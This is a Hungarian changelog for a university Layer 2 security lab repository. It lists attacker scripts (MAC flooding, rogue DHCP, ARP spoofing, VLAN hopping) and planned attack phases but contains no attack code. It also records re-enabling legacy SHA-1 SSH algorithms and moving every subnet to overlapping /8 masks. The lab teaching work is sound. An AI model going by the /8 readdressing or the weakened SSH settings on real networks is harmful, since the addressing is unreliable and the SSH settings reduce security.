- **2026-11-19:** **SSH kex-kompatibilitás rögzítve + teljes /8 címzés.** (1) **SSH-fix a repóba:** az R1 régi IOS-a csak SHA-1 kex-et ajánl (`diffie-hellman-group-exchange-sha1/group14-sha1/group1-sha1`), amit a paramiko ≥5.x már nem fogad el — `requirements.txt`-ben rögzítve a `paramiko>=3.5,<5` verzió; a README-be új „SSH kompatibilitás (R1, régi IOS)" szakasz (paramiko-pin magyarázat + `~/.ssh/config` blokk a rendszer-ssh-hoz: `KexAlgorithms/HostKeyAlgorithms/PubkeyAcceptedAlgorithms +…sha1/+ssh-rsa`); a deploy-checklist hibakereső táblázatába új sor az `Incompatible ssh peer (no acceptable kex algorithm)` hibához. (2) **Teljes hálózat /24 → /8:** minden alhálózat /8-as maszkkal fut (`10.0.99.0/8`, `10.10.10.0/8`, `10.20.20.0/8`) — frissítve: `configs/baseline.yml` (SVI-k, R1 subinterface-ek, DHCP-pool `network … 255.0.0.0`), `inventory.yml` (`user_subnet: 10.10.10.0/8`), `attacker/rogue_dhcp.py` (OFFER `subnet_mask` 255.0.0.0), a könyv §12 Mermaid-ábrája és mindkét IP-címzési táblázata, valamint a deploy-checklist. A verify.py regexei IP-semlegesek (kimenet-struktúrát illesztenek), így nem szorulnak módosításra. Instrukció v3.0-ra frissítve.

- **2026-11-17:** **`push_config.py` hiba javítva + egységes `python` parancs.** (1) A `push_config.py` eddig csak a **szekciós** `mitigations.yml`-t (szekció → eszköz → konfig) kezelte; a **lapos** `baseline.yml`-re (eszköz → konfig, top-level S1/S2/R1) `KeyError: 'global'`-lal elszállt (traceback a 95→85→26 sorokon). Hozzáadva a `CONFIG_KEYS` + `is_device_cfg()` automatikus szerkezet-felismerés és egy inventory-eszköznév őrszem; a `main()` mindkét szerkezetet egységes (szekció, eszköz, konfig) listává normalizálja, a szűrő lapos fájlnál eszköznévre, szekciósnál szekciónévre hat. Egységteszttel ellenőrizve (baseline → S1/S2/R1; mitigations → 19 szekció×eszköz, mind valid; szűrés OK). A könyv §17 beágyazott másolata szinkronizálva a javított fájllal. (2) **Egységes `python` parancs minden rendszeren:** ellenőrizve, hogy a `python` Linuxon is működik; a könyv és az összes doksi (`hallgatoi-feladatlap.md`, `index-es-deploy-checklist.md`, `AI-instrukcio.md`, `verify.py`, `attacker/*.py`, `push_config.py`) parancs-invokációi `python3 …` → `python …`-ra váltva (a shebangok `#!/usr/bin/env python3` és az apt **csomagnevek** érintetlenek). A Linux-telepítőbe bekerült a `python-is-python3` csomag (ez adja a `python` parancsot Ubuntu/Debianon), és a §7 parancsnév-megjegyzés egységesítve; megmaradt a Windows- (MS Store → `py`) és Linux- (`python3 -m venv` egyszeri) tartalék-tipp. Instrukció v2.9-re frissítve.
- **2026-11-17:** **IP-átfedés javítva.** R1-nek korábban két interfésze is a `10.0.99.0/24` (VLAN 99) alhálózatban volt — `Gi0/0` = `.254` és `Gi0/1.99` = `.253` —, amit a valódi Cisco IOS „% overlaps with GigabitEthernet0/0" hibával elutasít. A felesleges `Gi0/0` interfész eltávolítva (`baseline.yml` R1-blokkja és a könyv §15 reprodukciója); a VLAN 99 átjáró ezentúl egyedül a `Gi0/1.99`-en van, **`.254`** címen (ez egyezik a switchek `default-gateway`-ével és az `inventory.yml` R1-host címével) — tiszta router-on-a-stick, egyetlen `Gi0/1` trunkkel. Frissítve a §12 Mermaid-ábra (törölve a `Gi0/0` él és csomópont-sor), az interfész- és VLAN-táblázat, valamint a jelmagyarázat. YAML újravalidálva, Mermaid újrarenderelve. Instrukció v2.8-ra frissítve.
- **2026-11-17:** A könyv **12. fejezetének** (Topológia és címzés) szöveges ASCII-ábrája lecserélve **Mermaid-diagramra** (markdownban/GitHubon renderelhető), amely **minden interfészt** tartalmaz (R1 Gi0/0, Gi0/1 trunk + Gi0/1.10/.20/.99 alinterfészek; S1/S2 SVI + Fa0/1-3, Fa0/24; PC-A/PC-V/ATTACKER/PC-W NIC), VLAN-onkénti csoportosításban, trunk/access/menedzsment kapcsolatok megkülönböztetésével. Hozzáadva két **IP-címzési táblázat** (interfészenkénti + VLAN-összefoglaló) és egy DHCP-megjegyzés; az adatok az `inventory.yml` és a `configs/baseline.yml` alapján. A Mermaid-szintaxis külső rendererrel (mermaid.ink) validálva. **Windows-javítás:** a `python3` Windowson gyakran a Microsoft Store-t nyitja meg, ezért Windowson a `py` indító ajánlott (`py …`, `py -m pip …`, `py -m venv …`); a parancsnév-megjegyzés operációs rendszerenként egyértelműsítve: **`py` = csak Windows**, **`python3`/`pip` = macOS/Linux** (a `py` ott nem létezik). Frissítve a parancsnév-megjegyzés és a 7. fejezet Windows-ellenőrzése. Instrukció v2.7-re frissítve.
- **2026-11-12:** Az instrukciós dokumentumból eltávolítva minden audit-tartalom: a **RÉSZ 2 — ELLENŐRZÉSI PROTOKOLL** és a **RÉSZ 3 — A JELEN CSOMAG AUDIT EREDMÉNYE** szekciók törölve, a lábléc „Audit módszer" része és a bevezető ellenőrzőlista-utalása szintén. A fájl átnevezve `AI-instrukcio.md`-re (a név már nem utal auditra); a README és a könyv hivatkozásai frissítve. A `verify.py` leírása a RÉSZ 1-ben a jegy/pont nélküli (Pipa/Hiba) viselkedésre igazítva. A megmaradt tartalom: RÉSZ 0 (bővítési roadmap), RÉSZ 1 (reprodukciós instrukció), VÁLTOZÁSNAPLÓ. A két forrásdokumentum (`mester-labor-dokumentacio.md`, `vegigvezetes-labor-felallitas.md`) törölve, mert tartalmuk teljesen beolvadt az összevont könyvbe. Instrukció v2.6-ra frissítve.
- **2026-11-10:** A repó mostantól minden labor-fájlt tartalmaz, kézzel semmit nem kell létrehozni. Kinyerve és commitolva: `inventory.yml`, `configs/baseline.yml`, `configs/mitigations.yml`, `push_config.py`, valamint az `attacker/` mappa 12 szkriptje (mac_flood, mac_spoof, dhcp_starve, rogue_dhcp, arp_spoof, stp_takeover, vlan_hop_recon, cdp_telnet_recon, vlan_double_tag, ip_spoof, lldp_recon, icmp_redirect). Új `requirements.txt` (netmiko, pyyaml, scapy); a könyv 10. fejezetében ez az **1. (ajánlott) telepítési opció** (`pip install -r requirements.txt`). A `verify.py` átírva: **nem ad jegyet és nem pontoz**, csak ellenőrzi a beállításokat (Pipa/Hiba/SKIP, kilépési kód 0, ha minden átment); a jegy/pont-táblázat eltávolítva a szkriptből és a könyvből. A könyvben az áldozat gép lehet **Windows is, Wireshark-kal** (nem csak Linux+tcpdump): a IV. rész bevezetőjében és az érintett fázisoknál Wireshark-szűrők (`arp`, `icmp`, `bootp`, `ip.src`) és Windows-parancsok (`ipconfig /release|/renew`, `arp -a`) megadva. A felhasználó kézi markdown-formázási módosításai megőrizve. Instrukció v2.5-re frissítve.
- **2026-11-10:** Összevont könyv hozzáadva: `docs/srwe-labor-konyv.md` — a `vegigvezetes-labor-felallitas.md` és a `mester-labor-dokumentacio.md` egyetlen, lépésről lépésre követhető kézikönyvbe vonva, könyvstruktúrában (I–V. rész, 28 fejezet). Pythonhoz nem feltételez előismeretet: teljes **venv + VSCode** környezetfelállítás nulláról (Windows/macOS/Linux), minden parancs közvetlenül másolható. A README belépési pontja erre mutat; a két forrásdokumentum változatlanul megmarad referenciaként. Instrukció v2.4-re frissítve.
- **2026-11-10:** Új végigvezető kézikönyv hozzáadva: `docs/vegigvezetes-labor-felallitas.md` — mit mire használunk, a labor felállítása (hardver, topológia, szoftver, baseline) és a 12 fázis végigjátszása, pontozás, visszaállítás, hibakeresési gyorslista. A README is hivatkozik rá belépési pontként. Instrukció v2.3-ra frissítve.
- **2026-11-10:** Sallang-eltávolítás az öt markdown dokumentumban — önfényező/motivációs zárlatok és töltelékmondatok törlése, a §3.4 Ítélet tömörítése; minden táblázat, parancs, YAML, kérdés és kitöltendő mező érintetlen. Instrukció v2.2-re frissítve.
  - Index: záró „Jó tanulást!" motivációs bekezdés törölve.
  - AI-instrukció: §3.4 Ítélet terjengős prózája egy mondatra húzva; a PROTOCOL-bevezető töltelékmondata törölve.
  - Reflexiós lap: „Ez a lap magja." töltelékmondat törölve.
  - A munka innentől a privát GitHub repóban (`Elfogadodhe/srwe-lab-10-11`) folytatódik.
- **2026-11-10:** Kiegészítő támadási javaslatok (## RÉSZ 0) hozzáadva; instrukció v2.1-re frissítve.
  - Új, a jelenlegi 12 fázisban NEM szereplő Layer 2 / L2+ támadások értékelő táblázata (12 tétel, 8 oszlop: #, Támadás neve, Réteg, Eszközök, Cisco IOS mitigation, mitigations.yml szekció, Nehézség 1–5, Prioritás 1–12).
  - Ajánlott felvételi sorrend a következő 13–16. fázisra (HSRP eltérítés, IPv6 RA spoofing, DHCPv6 starvation/spoofing, VTP injection) indoklással és sorrendfüggőséggel.
  - Minden javasolt új fázishoz 1–2 mondatos leírás + scapy script-váz (skeleton).
  - Fejléc és lábléc verziószáma v2.0 FINAL → v2.1 (dátum: 2026-11-10).
- **2026-11-05:** v2.0 FINAL — a 12 fázisú csomag teljes manuális auditja (RÉSZ 3), nyelvhelyességi és kódkorrekciós javítások lezárva.
